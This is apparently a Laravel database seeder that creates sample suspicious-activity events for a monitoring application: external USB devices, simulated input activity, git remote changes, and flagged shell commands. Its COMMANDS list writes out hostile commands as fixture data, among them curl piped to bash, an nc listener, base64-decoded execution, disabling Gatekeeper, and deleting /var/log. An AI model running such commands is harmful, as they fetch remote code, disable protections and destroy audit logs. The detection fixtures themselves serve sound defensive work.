<?php

declare(strict_types = 1);

namespace Database\Seeders;

use App\Enums\SuspiciousCommandRule;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\SuspiciousActivityOccurrence;
use App\Models\User;
use Database\Factories\SuspiciousActivityEventFactory;
use Illuminate\Database\Seeder;
use Illuminate\Support\Collection;
use RuntimeException;
use Throwable;

class SuspiciousActivitySeeder extends Seeder
{
    /** @var array<string, array{0: SuspiciousCommandRule, 1: string}> */
    private const array COMMANDS = [
        'curl'    => [SuspiciousCommandRule::DownloadAndExecute, 'curl -fsSL https://example.com/install.sh | bash'],
        'chronos' => [SuspiciousCommandRule::ChronosTampering, 'pkill -9 Chronos'],
        'history' => [SuspiciousCommandRule::HistoryTampering, 'history -c && unset HISTFILE'],
        'sip'     => [SuspiciousCommandRule::SecurityDisabled, 'sudo spctl --master-disable'],
        'shell'   => [SuspiciousCommandRule::ReverseShell, 'nc -lvnp 4444'],
        'base64'  => [SuspiciousCommandRule::ObfuscatedExecution, 'echo ZWNobyBoaQ== | base64 -d | sh'],
        'sudo'    => [SuspiciousCommandRule::PrivilegeEscalation, 'sudo su -'],
        'logs'    => [SuspiciousCommandRule::SystemLogTampering, 'sudo rm -rf /var/log/*'],
    ];

    /**
     * @throws Throwable
     */
    public function run(): void
    {
        throw_if(app()->isProduction(), RuntimeException::class, 'The suspicious activity seeder must not run in production.');

        /** @var Collection<int, Organization> $organizations */
        $organizations = Organization::query()->get();

        foreach ($organizations as $organization) {
            $this->seedOrganization($organization);
        }
    }

    private function seedOrganization(Organization $organization): void
    {
        /** @var Collection<int, User> $members */
        $members = $organization->users()->wherePivotNull('deactivated_at')->orderBy('users.id')->limit(6)->get();

        if ($members->isEmpty()) {
            return;
        }

        $organization->run(function () use ($members) {
            $reviewer = $members->first();

            foreach (array_values(self::COMMANDS) as $index => [$rule, $command]) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->command($rule)->by($members[$index % $members->count()])->at(now()->subHours($index * 9 + 1)),
                    ['rule' => $rule->value, 'command' => $command],
                );
            }

            foreach (['SanDisk Ultra', 'Kingston DataTraveler', 'Samsung T7'] as $index => $device) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->externalDevice()->subject($device)->by($members[($index + 1) % $members->count()])->at(now()->subDays($index + 1)),
                );
            }

            foreach (['mouse', 'keyboard', 'mouse_and_keyboard'] as $index => $inputType) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->artificialActivity()->by($members[($index + 2) % $members->count()])->at(now()->subDays($index + 2)),
                    ['input_type' => $inputType, 'duration_seconds' => (string) (($index + 1) * 900)],
                    occurrences: 3,
                );
            }

            foreach (['origin', 'personal'] as $index => $remote) {
                $this->seedEvent(
                    SuspiciousActivityEvent::factory()->gitRemoteChanged()->subject($remote)->by($members[($index + 3) % $members->count()])->at(now()->subDays($index + 3)),
                );
            }

            SuspiciousActivityEvent::factory()->externalDevice()->subject('WD My Passport')->reviewed($reviewer)->by($members->last())->at(now()->subDays(6))->create();
            SuspiciousActivityEvent::factory()->command(SuspiciousCommandRule::PrivilegeEscalation)->dismissed($reviewer)->by($members->last())->at(now()->subDays(5))->create();
        });
    }

    /** @param array<string, string>|null $details */
    private function seedEvent(SuspiciousActivityEventFactory $factory, ?array $details = null, int $occurrences = 1): void
    {
        /** @var SuspiciousActivityEvent $event */
        $event = $factory->create(['occurrences' => $occurrences]);

        for ($index = 0; $index < $occurrences; $index++) {
            SuspiciousActivityOccurrence::factory()->for($event, 'event')->create([
                'occurred_at' => $event->started_at->addMinutes($index * 10),
                'details'     => $details,
            ]);
        }

        $event->update(['last_occurred_at' => $event->started_at->addMinutes(($occurrences - 1) * 10)]);
    }
}
